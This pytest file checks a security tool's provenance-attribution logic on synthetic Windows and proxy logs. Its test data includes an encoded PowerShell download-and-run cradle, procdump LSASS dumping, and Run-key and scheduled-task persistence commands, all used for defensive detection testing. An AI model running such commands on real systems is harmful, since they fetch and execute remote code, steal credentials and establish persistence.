"""Executable tests for PROV-1.4 (frozen spec: docs/experiment_design_qwen_roles.md §5.1, revision 4.5).

Each test names the clause or decision-table / matrix row whose PROV-level fact it checks. These tests verify the PROV policy only;
verdicts, compromise and triage belong to the not-yet-implemented AGG / COMP / TRIAGE policies.
"""
from __future__ import annotations

import base64
import hashlib
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from aegis.evaluation.evidence_policy import prov
from aegis.evaluation.evidence_policy.prov import (SEC, SYSMON, analyze_provenance, code_signature, content_hash, content_hash_tie,
                                                    credential_extraction_evidence, credential_store_access, download_origin,
                                                    event_record_identity, evidence_attributes, file_existence, file_size,
                                                    longest_decodable_prefix, process_attribution, raw_record_hash,
                                                    transfer_confirmations, validated_lsass_dump)
from aegis.security.schemas import NormalizedEvent

ROOT = Path(__file__).resolve().parents[2]
T0 = datetime(2026, 3, 22, 10, 21, 0, tzinfo=timezone.utc)
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
SYSOP = "Microsoft-Windows-Sysmon/Operational"


def t(sec: float) -> datetime:
    return T0 + timedelta(seconds=sec)


def b64ps(s: str) -> str:
    return base64.b64encode(s.encode("utf-16-le")).decode()


def ev(uid: str, ts, **kw) -> NormalizedEvent:
    return NormalizedEvent(event_uid=f"x:{uid}", dataset="x", record_ref=f"x.jsonl#{uid}", timestamp=ts, **kw)


def sysmon1(uid, ts, pid, image, guid, cmd=None, ppid=1000, host="ws44", rid=None):
    return ev(uid, ts, event_id=1, hostname=host, process_id=pid, process_name=image, parent_process_id=ppid, command_line=cmd,
              provider=SYSMON, channel=SYSOP, category="process_creation",
              metadata={"EventRecordID": rid or abs(hash(uid)) % 10**6, "ProcessGuid": guid})


def sec4688(uid, ts, pid, image, cmd=None, ppid=1000, host="ws44", rid=None):
    return ev(uid, ts, event_id=4688, hostname=host, process_id=pid, process_name=image, parent_process_id=ppid, command_line=cmd,
              provider=SEC, channel="Security", category="process_creation", metadata={"EventRecordID": rid or abs(hash(uid)) % 10**6})


def sysmon3(uid, ts, pid, image, guid, dst="198.51.100.23", port=80, src="10.30.4.44", host="ws44"):
    md = {"EventRecordID": abs(hash(uid)) % 10**6}
    if guid:
        md["ProcessGuid"] = guid
    return ev(uid, ts, event_id=3, hostname=host, process_id=pid, process_name=image, source_ip=src, dest_ip=dst, dest_port=port,
              provider=SYSMON, channel=SYSOP, category="network_connection", metadata=md)


def proxy(uid, ts, dst="198.51.100.23", port=80, src="10.30.4.44", status=200, nbytes=4812, url="http://198.51.100.23/inv.ps1"):
    return ev(uid, ts, source_ip=src, dest_ip=dst, dest_port=port, provider="WebProxy", category="proxy_http",
              metadata={"source_record_id": f"pxy-{uid}", "method": "GET", "url": url, "status": status, "bytes_received": nbytes})


def sysmon11(uid, ts, pid, image, guid, path, host="ws44"):
    return ev(uid, ts, event_id=11, hostname=host, process_id=pid, process_name=image, provider=SYSMON, channel=SYSOP,
              category="file_creation", metadata={"EventRecordID": abs(hash(uid)) % 10**6, "ProcessGuid": guid, "TargetFilename": path})


def sysmon_hash(uid, ts, eid, guid, path, hashes, host="ws44"):
    field = "Hash" if eid == 15 else "Hashes"
    return ev(uid, ts, event_id=eid, hostname=host, provider=SYSMON, channel=SYSOP, category="file_hash",
              metadata={"EventRecordID": abs(hash(uid)) % 10**6, "ProcessGuid": guid, "TargetFilename": path, field: hashes})


def edr(uid, ts, guid, path, sha, host="ws44", **extra):
    md = {"edr_product": "ExampleEDR", "field_doc_ref": "assumed: synthetic test record", "hash_algorithm": "SHA256", "hash": sha,
          "target_path": path, "event_time": ts.isoformat(), "process_guid": guid, "source_record_id": f"edr-{uid}"}
    md.update(extra)
    return ev(uid, ts, hostname=host, provider="ExampleEDR", category="edr_file", metadata=md)


def sysmon10(uid, ts, src_guid, target, access="0x1010", host="ws44"):
    return ev(uid, ts, event_id=10, hostname=host, provider=SYSMON, channel=SYSOP,
              metadata={"EventRecordID": abs(hash(uid)) % 10**6, "SourceProcessGuid": src_guid, "TargetImage": target,
                        "GrantedAccess": access})


def sec4698(uid, ts, task, host="ws44"):
    return ev(uid, ts, event_id=4698, hostname=host, provider=SEC, channel="Security", category="scheduled_task_creation",
              metadata={"EventRecordID": abs(hash(uid)) % 10**6, "TaskName": task})


G_PS = "{3e7d2b90-88c1-65fd-7d02-000000003f00}"
G_RIVAL = "{77777777-0000-0000-0000-000000000000}"
SCRIPT5 = ("(New-Object Net.WebClient).DownloadFile('http://198.51.100.23/inv.ps1','C:\\Users\\Public\\inv.ps1'); "
           "& 'C:\\Users\\Public\\inv.ps1'")
CMD5 = "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand " + b64ps(SCRIPT5)
SHA_A = hashlib.sha256(b"inv.ps1 bytes").hexdigest()


def download_scenario(extra=()):
    """Draft-5-like download: Sysmon 1 (encoded cradle), Sysmon 3 to the URL host, attributed proxy 200, Sysmon 11 at the path."""
    return [sysmon1("p", t(7), 6602, PS, G_PS, CMD5, ppid=2210),
            sysmon3("n", t(9), 6602, PS, G_PS),
            proxy("px", t(9)),
            sysmon11("f", t(10), 6602, PS, G_PS, "C:\\Users\\Public\\inv.ps1"),
            *extra]


def bis_of(res, uid, kind=None):
    return [b for b in res.bis_of(f"x:{uid}") if kind is None or b.kind == kind]


# =========================================================================== spec binding
def test_spec_hash_matches_frozen_manifest():
    """The implementation names the frozen PROV-1.4 section it implements."""
    m = json.loads((ROOT / "evaluation/freeze/freeze_manifest_rev4_5.json").read_text(encoding="utf-8"))
    assert prov.FROZEN_SPEC_SHA256 == m["policy_specifications"]["PROV-1.4"]["spec_sha256"]
    assert prov.POLICY_ID == "PROV-1.4"


# =========================================================================== (1) event-record identity
def test_windows_identity_needs_computer_channel_provider_and_record_id():
    full = sysmon1("a", t(0), 1, PS, "{g}", rid=5)
    assert event_record_identity(full).kind == "windows"
    assert event_record_identity(full).key == ("ws44", SYSOP, SYSMON, "5")
    no_channel = full.model_copy(update={"channel": None})
    assert event_record_identity(no_channel).kind == "none"          # EventRecordID alone is never an identity


def test_same_record_id_in_another_channel_is_distinct():
    a = sec4688("a", t(0), 10, PS, rid=77)
    b = sysmon1("b", t(0), 10, PS, "{g}", rid=77)
    res = analyze_provenance([a, b])
    assert set(res.records) == {"x:a", "x:b"} and not res.duplicates and not res.collisions


def test_reingested_record_counts_once_and_is_order_independent():
    a = sysmon3("a", t(0), 1, PS, "{g}")
    copy = a.model_copy(update={"event_uid": "x:zz", "record_ref": "reingest.jsonl#1"})
    for order in ([a, copy], [copy, a]):
        res = analyze_provenance(order)
        assert list(res.records) == ["x:a"] and res.duplicates == {"x:zz": "x:a"}


def test_collision_same_identity_different_content_kept_and_flagged():
    a = sysmon3("a", t(0), 1, PS, "{g}")
    b = a.model_copy(update={"event_uid": "x:b", "record_ref": "x#b", "dest_port": 443})
    res = analyze_provenance([a, b])
    assert set(res.records) == {"x:a", "x:b"}
    assert res.collisions == [["x:a", "x:b"]] and any(f.kind == "record_identity_collision" for f in res.flags)


def test_records_without_native_identity_deduplicate_by_raw_hash_only():
    a = ev("a", t(0), category="auth_failure", hostname="h", source_ip="1.2.3.4", username="u")
    b = a.model_copy(update={"event_uid": "x:b", "record_ref": "x#b"})
    c = a.model_copy(update={"event_uid": "x:c", "record_ref": "x#c", "username": "v"})
    res = analyze_provenance([a, b, c])
    assert res.duplicates == {"x:b": "x:a"} and set(res.records) == {"x:a", "x:c"}


def test_raw_record_hash_excludes_only_ingestion_bookkeeping():
    a = sysmon3("a", t(0), 1, PS, "{g}")
    assert raw_record_hash(a) == raw_record_hash(a.model_copy(update={"event_uid": "x:q", "record_ref": "r", "dataset": "d"}))
    assert raw_record_hash(a) != raw_record_hash(a.model_copy(update={"dest_port": 81}))


@pytest.mark.parametrize("ts,reason", [(None, "no timestamp"), (datetime(2026, 1, 1, 10, 0, 0), "timestamp without timezone")])
def test_malformed_records_are_excluded_and_counted(ts, reason):
    good = sysmon3("g", t(0), 1, PS, "{g}")
    bad = ev("bad", ts, category="network_connection", hostname="ws44")
    res = analyze_provenance([good, bad])
    assert res.malformed == {"x:bad": reason} and "x:bad" not in res.records and "x:bad" not in res.record_bi


# =========================================================================== (2) process identity
def test_process_guid_identity_is_per_computer():
    a = sysmon1("a", t(0), 1, PS, "{same}", host="h1")
    b = sysmon1("b", t(0), 1, PS, "{same}", host="h2")
    res = analyze_provenance([a, b])
    assert res.process_identity["x:a"].key != res.process_identity["x:b"].key


def test_fallback_identity_from_latest_preceding_creation_with_matching_image():
    c1 = sec4688("c1", t(0), 500, PS, "powershell -c 1")
    c2 = sec4688("c2", t(100), 500, PS, "powershell -c 2")          # PID reused by a new instance (no termination needed)
    n = ev("n", t(150), category="network_connection", hostname="ws44", process_id=500, process_name=PS, dest_ip="1.1.1.1",
           dest_port=443, provider="GenericNet")
    res = analyze_provenance([c1, c2, n])
    assert res.process_identity["x:n"].key == res.process_identity["x:c2"].key
    assert res.process_identity["x:n"].kind == "start"


def test_pid_reuse_guard_termination_before_record_gives_unanchored():
    c = sec4688("c", t(0), 500, PS, "powershell -c 1")
    term = ev("term", t(10), event_id=4689, hostname="ws44", process_id=500, process_name=PS, provider=SEC, channel="Security",
              metadata={"EventRecordID": 9})
    n = ev("n", t(20), category="network_connection", hostname="ws44", process_id=500, process_name=PS, dest_ip="1.1.1.1",
           dest_port=443, provider="GenericNet")
    res = analyze_provenance([c, term, n])
    assert res.process_identity["x:n"].kind == "unanchored"
    assert any(f.kind == "anchor_after_termination" for f in res.flags)


@pytest.mark.parametrize("case", ["image_mismatch", "no_creation", "no_image", "pid_alone"])
def test_unanchored_when_identity_cannot_be_established(case):
    c = sec4688("c", t(0), 500, PS, "powershell -c 1")
    image = {"image_mismatch": r"C:\Windows\System32\cmd.exe", "no_creation": PS, "no_image": None, "pid_alone": None}[case]
    pid = 501 if case == "no_creation" else 500
    n = ev("n", t(5), category="network_connection", hostname="ws44", process_id=pid, process_name=image, dest_ip="1.1.1.1",
           dest_port=443, provider="GenericNet")
    res = analyze_provenance([c, n])
    assert res.process_identity["x:n"].kind == "unanchored"
    assert process_attribution("x:n", res) is None                     # PID or process name alone never attributes


def test_equally_latest_conflicting_creations_are_ambiguous():
    a = sec4688("a", t(0), 500, PS, "powershell -c a", ppid=1)
    b = sec4688("b", t(0), 500, PS, "powershell -c b", ppid=2)
    n = ev("n", t(5), category="network_connection", hostname="ws44", process_id=500, process_name=PS, dest_ip="1.1.1.1",
           dest_port=443, provider="GenericNet")
    res = analyze_provenance([a, b, n])
    assert res.process_identity["x:n"].kind == "unanchored"
    assert res.process_identity["x:a"].kind == res.process_identity["x:b"].kind == "unanchored"     # IP-8
    assert any(f.kind == "creation_identity_conflict" for f in res.flags)
    assert any(f.kind == "anchor_ambiguous" for f in res.flags)


def test_identical_creation_records_with_different_record_ids_share_one_identity():
    a = sec4688("a", t(0), 500, PS, "powershell -c a", ppid=1, rid=11)
    b = sec4688("b", t(0), 500, PS, "powershell -c a", ppid=1, rid=12)
    res = analyze_provenance([a, b])
    assert res.process_identity["x:a"].key == res.process_identity["x:b"].key and res.process_identity["x:a"].kind == "start"


def test_unanchored_records_cannot_link_merge_or_be_entailed():
    n1 = ev("n1", t(0), category="network_connection", hostname="ws44", process_id=9, process_name=PS, dest_ip="9.9.9.9",
            dest_port=80, provider="GenericNet")
    n2 = n1.model_copy(update={"event_uid": "x:n2", "record_ref": "x#n2", "timestamp": t(10)})
    res = analyze_provenance([n1, n2])
    flows = [b for b in res.behaviour_instances if b.kind == "network_flow"]
    assert len(flows) == 2 and all(not b.anchored and not b.entailed and b.root.startswith("BI:") for b in flows)


def test_4688_sysmon1_merge_when_all_keys_match():
    s = sysmon1("s", t(0), 6602, PS, G_PS, "powershell -c x", ppid=2210)
    a = sec4688("a", t(1), 6602, PS.upper(), "powershell -c x", ppid=2210)
    res = analyze_provenance([s, a])
    assert res.merges == [("x:a", "x:s")]
    assert res.process_identity["x:a"].key == res.process_identity["x:s"].key
    starts = [b for b in res.behaviour_instances if b.kind == "process_start"]
    assert len(starts) == 1 and starts[0].record_uids == ["x:a", "x:s"]          # both records stay


def test_4688_without_command_line_still_merges_check_skipped():
    res = analyze_provenance([sysmon1("s", t(0), 6602, PS, G_PS, "powershell -c x", ppid=2210),
                              sec4688("a", t(1), 6602, PS, None, ppid=2210)])
    assert res.merges == [("x:a", "x:s")]


@pytest.mark.parametrize("change", ["pid", "image", "ppid", "cmd", "dt", "host"])
def test_4688_sysmon1_no_merge_when_a_key_differs(change):
    s = sysmon1("s", t(0), 6602, PS, G_PS, "powershell -c x", ppid=2210)
    kw = dict(uid="a", ts=t(1), pid=6602, image=PS, cmd="powershell -c x", ppid=2210, host="ws44")
    kw.update({"pid": {"pid": 6603}, "image": {"image": r"C:\x\powershell.exe"}, "ppid": {"ppid": 1},
               "cmd": {"cmd": "powershell -c y"}, "dt": {"ts": t(3)}, "host": {"host": "other"}}[change])
    res = analyze_provenance([s, sec4688(**kw)])
    assert res.merges == []
    assert res.process_identity["x:a"].key != res.process_identity["x:s"].key


def test_4688_sysmon1_ambiguous_candidates_no_merge_and_flag():
    a = sec4688("a", t(1), 6602, PS, None, ppid=2210)
    s1 = sysmon1("s1", t(0), 6602, PS, "{g1}", "powershell -c x", ppid=2210)
    s2 = sysmon1("s2", t(2), 6602, PS, "{g2}", "powershell -c x", ppid=2210)
    res = analyze_provenance([a, s1, s2])
    assert res.merges == [] and any(f.kind == "merge_ambiguous" for f in res.flags)


# =========================================================================== (3) behaviour instances, attribution, entailment
def test_network_flow_merges_within_60s_and_splits_after():
    recs = [sysmon1("p", t(0), 1, PS, "{g}", "x"), sysmon3("n1", t(1), 1, PS, "{g}", port=80),
            sysmon3("n2", t(50), 1, PS, "{g}", port=80), sysmon3("n3", t(200), 1, PS, "{g}", port=80),
            sysmon3("n4", t(2), 1, PS, "{g}", port=443)]
    res = analyze_provenance(recs)
    flows = sorted((b.record_uids for b in res.behaviour_instances if b.kind == "network_flow"))
    assert flows == [["x:n1", "x:n2"], ["x:n3"], ["x:n4"]]


def test_proxy_attributed_to_exactly_one_process_joins_its_flow():
    """Row 9a: the proxy record is attributed because exactly one process has a matching connection."""
    res = analyze_provenance(download_scenario())
    pk = res.process_identity["x:p"].key
    assert res.proxy_attribution == {"x:px": pk}
    flow = bis_of(res, "px", "network_flow")[0]
    assert set(flow.record_uids) == {"x:n", "x:px"}
    assert transfer_confirmations(pk, res) == ["x:px"]


@pytest.mark.parametrize("case,expect", [
    ("rival_process", "ambiguous"),                     # rows 9l / 9m, matrix PROV-ATTR
    ("no_connection", "no connection"),
    ("other_port", "no connection"),
    ("too_late", "no connection"),
    ("only_unanchored", "unanchored")])
def test_proxy_attribution_fails_closed(case, expect):
    recs = download_scenario()
    if case == "rival_process":
        recs.append(sysmon3("rival", t(9), 7777, r"C:\Windows\System32\curl.exe", G_RIVAL))
    elif case == "no_connection":
        recs = [r for r in recs if r.event_uid != "x:n"]
    elif case == "other_port":
        recs = [r if r.event_uid != "x:px" else proxy("px", t(9), port=8080) for r in recs]
    elif case == "too_late":
        recs = [r if r.event_uid != "x:px" else proxy("px", t(15)) for r in recs]
    elif case == "only_unanchored":
        recs = [r for r in recs if r.event_uid != "x:n"] + [
            ev("nu", t(9), category="network_connection", hostname="ws44", process_id=4242, process_name=PS,
               source_ip="10.30.4.44", dest_ip="198.51.100.23", dest_port=80, provider="GenericNet")]
    res = analyze_provenance(recs)
    assert "x:px" in res.unattributed_proxy and expect in res.unattributed_proxy["x:px"]
    assert process_attribution("x:px", res) is None
    assert transfer_confirmations(res.process_identity["x:p"].key, res) == []
    assert any(f.kind == "proxy_unattributed" for f in res.flags)


def test_entailment_by_decoded_command_gives_the_process_root():
    """Draft 5: destination and path are literal in the decoded command -> entailed -> one provenance root (the PI)."""
    res = analyze_provenance(download_scenario())
    pk = res.process_identity["x:p"].key
    for uid, kind in (("n", "network_flow"), ("f", "file_write")):
        b = bis_of(res, uid, kind)[0]
        assert b.entailed and b.root == f"PI:{pk}" and b.entailing_record_uid == "x:p"


def test_non_entailed_bi_gets_its_own_root():
    res = analyze_provenance([sysmon1("p", t(0), 1, PS, "{g}", "powershell -c Get-Date"),
                              sysmon3("n", t(1), 1, PS, "{g}", dst="203.0.113.9")])
    b = bis_of(res, "n", "network_flow")[0]
    assert b.entailed is False and b.root == f"BI:{b.bi_id}" and b.observable == "OBS:203.0.113.9"


def test_longest_validly_decodable_prefix_supports_entailment():
    script = "$u='http://203.0.113.77/a'; " + "A" * 40
    tok = b64ps(script)
    truncated = "powershell -EncodedCommand " + tok[:-3]          # no longer valid base64 as a whole
    assert prov.decode_encoded_command(truncated) is None
    prefix = longest_decodable_prefix(truncated)
    assert prefix is not None and prefix.startswith("$u='http://203.0.113.77/a'")
    res = analyze_provenance([sysmon1("p", t(0), 1, PS, "{g}", truncated), sysmon3("n", t(1), 1, PS, "{g}", dst="203.0.113.77")])
    assert bis_of(res, "n", "network_flow")[0].entailed


@pytest.mark.parametrize("cmd,entailed", [("procdump.exe -ma lsass.exe C:\\t\\x.dmp", True),
                                          ("procdump.exe -ma lsass C:\\t\\x.dmp", False)])   # IP-4: literal image name
def test_process_access_entailment_uses_the_literal_target_image_name(cmd, entailed):
    res = analyze_provenance([sysmon1("p", t(0), 3, r"C:\t\procdump.exe", "{g}", cmd),
                              sysmon10("acc", t(1), "{g}", r"C:\Windows\System32\lsass.exe")])
    b = bis_of(res, "acc", "process_access")[0]
    assert b.entailed is entailed and b.observable == r"c:\windows\system32\lsass.exe"


def test_registry_set_entailed_by_key_in_command():
    key = r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run\upd"
    reg = ev("r", t(1), event_id=13, hostname="ws44", provider=SYSMON, channel=SYSOP, category="registry_modification",
             metadata={"EventRecordID": 3, "ProcessGuid": "{g}", "TargetObject": key, "Details": "C:\\u.exe"})
    res = analyze_provenance([sysmon1("p", t(0), 1, r"C:\Windows\System32\reg.exe", "{g}", f'reg add "{key}" /d C:\\u.exe'), reg])
    b = bis_of(res, "r", "registry_set")[0]
    assert b.entailed and b.root.startswith("PI:")


def test_task_command_and_its_4698_record_are_one_root():
    """Worked example E9 / row 14d / matrix IND-I1: the 4698 task BI is entailed by the command that names it."""
    p = sysmon1("p", t(0), 4, r"C:\Windows\System32\schtasks.exe", "{gt}", "schtasks /create /tn Updater /tr C:\\u.exe /sc onlogon")
    res = analyze_provenance([p, sec4698("task", t(1), "\\Updater")])
    b = bis_of(res, "task", "service_task")[0]
    assert b.entailed and b.root == f"PI:{res.process_identity['x:p'].key}" and b.observable == "task:ws44:\\updater"


@pytest.mark.parametrize("namers", [0, 2])
def test_task_entailment_fails_closed_without_exactly_one_naming_process(namers):
    recs = [sec4698("task", t(5), "Updater")]
    for i in range(namers):
        recs.append(sysmon1(f"p{i}", t(i), 10 + i, r"C:\Windows\System32\schtasks.exe", f"{{g{i}}}", "schtasks /create /tn Updater"))
    res = analyze_provenance(recs)
    b = bis_of(res, "task", "service_task")[0]
    assert b.entailed is False and b.root == f"BI:{b.bi_id}"
    assert any(f.kind == "service_task_entailment_ambiguous" for f in res.flags) == (namers == 2)


def test_m7_write_and_task_registration_have_distinct_roots_and_observables():
    """Row 7b / matrix IND-M7: PI-A writes u.exe (not entailed by its command); its child PI-B registers the task."""
    a = sysmon1("a", t(0), 100, PS, "{ga}", "powershell -c Get-CimInstance Win32_Product")
    w = sysmon11("w", t(1), 100, PS, "{ga}", "C:\\Users\\Public\\u.exe")
    b = sysmon1("b", t(11), 101, r"C:\Windows\System32\cmd.exe", "{gb}",
                "cmd.exe /c schtasks /create /tn Updater /tr C:\\Users\\Public\\u.exe /sc onlogon", ppid=100)
    res = analyze_provenance([a, w, b, sec4698("task", t(12), "\\Updater")])
    write, task = bis_of(res, "w", "file_write")[0], bis_of(res, "task", "service_task")[0]
    assert write.entailed is False and write.root == f"BI:{write.bi_id}"
    assert task.root == f"PI:{res.process_identity['x:b'].key}"
    assert write.root != task.root and write.observable != task.observable


def test_authentication_bi_groups_one_key():
    f = [ev(f"f{i}", t(i), category="auth_failure", event_id=4625, provider=SEC, channel="Security", hostname="srv07",
            source_ip="203.0.113.88", username="backupadmin", metadata={"EventRecordID": 100 + i}) for i in range(3)]
    other = ev("o", t(5), category="auth_failure", event_id=4625, provider=SEC, channel="Security", hostname="srv07",
               source_ip="203.0.113.89", username="backupadmin", metadata={"EventRecordID": 200})
    res = analyze_provenance(f + [other])
    auth = sorted(len(b.record_uids) for b in res.behaviour_instances if b.kind == "authentication")
    assert auth == [1, 3]


def test_one_instant_with_different_utc_offsets_is_one_identity_and_one_order():
    plus5 = timezone(timedelta(hours=5))
    a = sec4688("a", t(0), 500, PS, "powershell -c a", rid=1)
    b = sec4688("b", t(0).astimezone(plus5), 500, PS, "powershell -c a", rid=2)
    res = analyze_provenance([a, b])
    assert res.process_identity["x:a"].key == res.process_identity["x:b"].key
    assert prov.ordering_key(a)[0] == prov.ordering_key(b)[0]


def test_outputs_are_invariant_under_input_permutation():
    recs = download_scenario([sysmon3("rival", t(30), 7777, r"C:\Windows\System32\curl.exe", G_RIVAL, dst="198.51.100.99"),
                              sec4688("p4688", t(7.5), 6602, PS, CMD5, ppid=2210),
                              sec4698("task", t(40), "Updater"),
                              sysmon10("acc", t(41), G_PS, r"C:\Windows\System32\lsass.exe")])
    ref = analyze_provenance(recs).model_dump_json()
    rng = random.Random(42)
    for _ in range(25):
        shuffled = recs[:]
        rng.shuffle(shuffled)
        assert analyze_provenance(shuffled).model_dump_json() == ref


# =========================================================================== (4) source-record semantics
def test_file_existence_sources():
    assert file_existence(sysmon11("f", t(0), 1, PS, "{g}", "C:\\a.txt")) == "C:\\a.txt"
    assert file_existence(sysmon1("p", t(0), 1, PS, "{g}", "x")) is None
    assert file_existence(edr("e", t(0), "{g}", "C:\\a.exe", SHA_A)) == "C:\\a.exe"


def test_file_size_only_from_documented_edr_field():
    assert file_size(sysmon11("f", t(0), 1, PS, "{g}", "C:\\a.txt")) is None
    assert file_size(proxy("px", t(0))) is None                         # bytes_received is a transfer size, not a file size
    assert file_size(edr("e", t(0), "{g}", "C:\\a", SHA_A, file_size=1234)) == 1234
    assert file_size(edr("e", t(0), "{g}", "C:\\a", SHA_A, field_doc_ref="", file_size=1234)) is None


@pytest.mark.parametrize("rec,ok", [
    (sysmon_hash("h15", t(0), 15, "{g}", "C:\\d\\a.ps1", "SHA256=" + SHA_A.upper()), True),
    (sysmon_hash("h15m", t(0), 15, "{g}", "C:\\d\\a.ps1", "MD5=" + "a" * 32), False),
    (sysmon_hash("h29s", t(0), 29, "{g}", "C:\\d\\a.ps1", "SHA256=" + SHA_A), False),     # 29 is PE-only: never a script
    (sysmon_hash("h29e", t(0), 29, "{g}", "C:\\d\\a.exe", "SHA256=" + SHA_A), True),
    (sysmon_hash("h29bad", t(0), 29, "{g}", "C:\\d\\a.exe", "SHA256=xyz"), False),
    (sysmon11("f", t(0), 1, PS, "{g}", "C:\\d\\a.exe"), False),                          # 11 carries no hash
    (edr("e", t(0), "{g}", "C:\\d\\a.ps1", SHA_A), True),
    (edr("em", t(0), "{g}", "C:\\d\\a.ps1", SHA_A, hash_algorithm="MD5"), False),
    (edr("ed", t(0), "{g}", "C:\\d\\a.ps1", SHA_A, field_doc_ref=""), False),
    (edr("et", t(0), "{g}", "C:\\d\\a.ps1", SHA_A, event_time="yesterday"), False)])
def test_content_hash_admissibility(rec, ok):
    ch = content_hash(rec)
    assert (ch is not None) is ok
    if ch is not None:
        assert ch.sha256 == SHA_A and ch.edr_dependent == (rec.category == "edr_file")


def test_download_origin_is_the_proxy_url_never_the_command_url():
    assert download_origin(proxy("px", t(0))) == "http://198.51.100.23/inv.ps1"
    assert download_origin(sysmon1("p", t(0), 1, PS, "{g}", CMD5)) is None


@pytest.mark.parametrize("status,nbytes,ok", [(200, 4812, True), (204, 1, True), (404, 4812, False), (200, 0, False), ("x", 1, False)])
def test_transfer_confirmation_needs_2xx_and_bytes(status, nbytes, ok):
    recs = [r if r.event_uid != "x:px" else proxy("px", t(9), status=status, nbytes=nbytes) for r in download_scenario()]
    res = analyze_provenance(recs)
    assert (transfer_confirmations(res.process_identity["x:p"].key, res) == ["x:px"]) is ok


def test_code_signature_always_fails_closed_even_with_signature_fields_on_sysmon1():
    p = sysmon1("p", t(0), 1, PS, "{g}", "x")
    p.metadata.update({"Signed": True, "SignatureStatus": "Valid", "Publisher": "Vendor"})
    sig = code_signature(p)
    assert sig.admissible is False and "B-3" in sig.reason


def test_sysmon10_is_an_access_request_never_a_read():
    """Rows 1a / 12b: Sysmon 10 establishes requested access only."""
    acc = credential_store_access(sysmon10("acc", t(0), "{g}", r"C:\Windows\System32\lsass.exe", access="0x1010"))
    assert acc.semantics == "access_requested" and acc.memory_read_established is False and acc.granted_access == "0x1010"
    assert credential_store_access(sysmon11("f", t(0), 1, PS, "{g}", "C:\\lsass.dmp")) is None


S1_GUID = "{aaaaaaaa-0000-0000-0000-000000000001}"
S1_KEY = f"guid|ws44|{S1_GUID}"


def _dump(**kw):
    base = dict(file_size=48234496, file_type="windows_minidump", file_type_basis="content_signature_MDMP")
    base.update(kw)
    return edr("dump", t(5), S1_GUID, "C:\\Windows\\Temp\\lsass.dmp", hashlib.sha256(b"dump").hexdigest(), **base)


@pytest.mark.parametrize("rec,ok", [
    (_dump(), True),                                                   # rows 1f / 1d (EDR-dependent)
    (_dump(file_type_basis="file_extension"), False),
    (_dump(file_size=0), False),
    (_dump(file_type="unknown"), False),
    (_dump(process_guid="{bbbbbbbb-0000-0000-0000-000000000002}"), False),
    (_dump(event_time=t(-60).isoformat()), False),
    (_dump(field_doc_ref=""), False),
    (sysmon11("s11", t(5), 1, r"C:\t\procdump.exe", S1_GUID, "C:\\Windows\\Temp\\lsass.dmp"), False)])   # row 1g
def test_validated_lsass_dump_requires_structural_validation(rec, ok):
    assert validated_lsass_dump(rec, S1_KEY, t(0)) is ok


def test_independent_credential_extraction_route_is_closed():
    assert credential_extraction_evidence(sysmon10("acc", t(0), "{g}", r"C:\Windows\System32\lsass.exe")) is None


# ---------------------------------------------------------------- non-circular content-hash tie (rows 8g, 9e, 9k)
def _tie(recs, uid="h"):
    return content_hash_tie(f"x:{uid}", analyze_provenance(recs))


def test_hash_tie_positive_edr_is_edr_dependent():
    """Row 9e (EDR-dependent): EDR hash of the named path, same process, after the separate proxy transfer."""
    r = _tie(download_scenario([edr("h", t(11), G_PS, "C:\\Users\\Public\\inv.ps1", SHA_A)]))
    assert r.tied and r.transfer_record_uids == ["x:px"] and r.edr_dependent


def test_hash_tie_positive_sysmon29_for_a_pe_download():
    """Row 8g (Sysmon 29 variant): a PE download tied by a Sysmon 29 record and the separate proxy record."""
    script = "(New-Object Net.WebClient).DownloadFile('http://198.51.100.60/agent.exe','C:\\ProgramData\\Agent\\agent.exe')"
    cmd = "powershell.exe -NoProfile -EncodedCommand " + b64ps(script)
    recs = [sysmon1("p", t(0), 5100, PS, "{g8}", cmd), sysmon3("n", t(2), 5100, PS, "{g8}", dst="198.51.100.60"),
            proxy("px", t(3), dst="198.51.100.60", url="http://198.51.100.60/agent.exe"),
            sysmon_hash("h", t(5), 29, "{g8}", "C:\\ProgramData\\Agent\\agent.exe", "SHA256=" + SHA_A.upper())]
    r = _tie(recs)
    assert r.tied and not r.edr_dependent


@pytest.mark.parametrize("case,reason", [
    ("only_hash", "no independent transfer confirmation"),
    ("hash_dressed_as_transfer", "no independent transfer confirmation"),
    ("hash_before_transfer", "precedes"),
    ("other_process", "no unique supported process attribution"),
    ("other_path", "not the path named"),
    ("no_attribution", "inadmissible"),
    ("bad_algorithm", "inadmissible"),
    ("sysmon29_script", "inadmissible"),          # row 9k
    ("ambiguous_proxy", "no independent transfer confirmation")])
def test_hash_tie_fails_closed(case, reason):
    path = "C:\\Users\\Public\\inv.ps1"
    h = edr("h", t(11), G_PS, path, SHA_A)
    recs = download_scenario()
    if case == "only_hash":
        recs = [r for r in recs if r.event_uid != "x:px"]
    elif case == "hash_dressed_as_transfer":
        recs = [r for r in recs if r.event_uid != "x:px"]
        h = edr("h", t(11), G_PS, path, SHA_A, status=200, bytes_received=4812, url="http://198.51.100.23/inv.ps1")
    elif case == "hash_before_transfer":
        h = edr("h", t(8), G_PS, path, SHA_A)
    elif case == "other_process":
        h = edr("h", t(11), "{99999999-0000-0000-0000-000000000000}", path, SHA_A)
    elif case == "other_path":
        h = edr("h", t(11), G_PS, "C:\\Users\\Public\\other.ps1", SHA_A)
    elif case == "no_attribution":
        h = edr("h", t(11), "", path, SHA_A)
    elif case == "bad_algorithm":
        h = edr("h", t(11), G_PS, path, SHA_A, hash_algorithm="MD5")
    elif case == "sysmon29_script":
        h = sysmon_hash("h", t(11), 29, G_PS, path, "SHA256=" + SHA_A)
    elif case == "ambiguous_proxy":
        recs.append(sysmon3("rival", t(9), 7777, r"C:\Windows\System32\curl.exe", G_RIVAL))
    r = _tie(recs + [h])
    assert not r.tied and reason in r.reason


# =========================================================================== (5) evidence attributes
def test_evidence_attributes_of_entailed_and_non_entailed_bis():
    res = analyze_provenance(download_scenario([sysmon3("n2", t(30), 6602, PS, G_PS, dst="203.0.113.5")]))
    ent = evidence_attributes(bis_of(res, "n", "network_flow")[0])
    other = evidence_attributes(bis_of(res, "n2", "network_flow")[0])
    assert ent.evidence_provenance == "local" and ent.derived_from_command_record_uid == "x:p"
    assert ent.behaviour_root == f"PI:{res.process_identity['x:p'].key}" and ent.observable == "OBS:198.51.100.23"
    assert other.derived_from_command_record_uid is None and other.behaviour_root.startswith("BI:")


# =========================================================================== frozen drafts v7 (read-only cross-check)
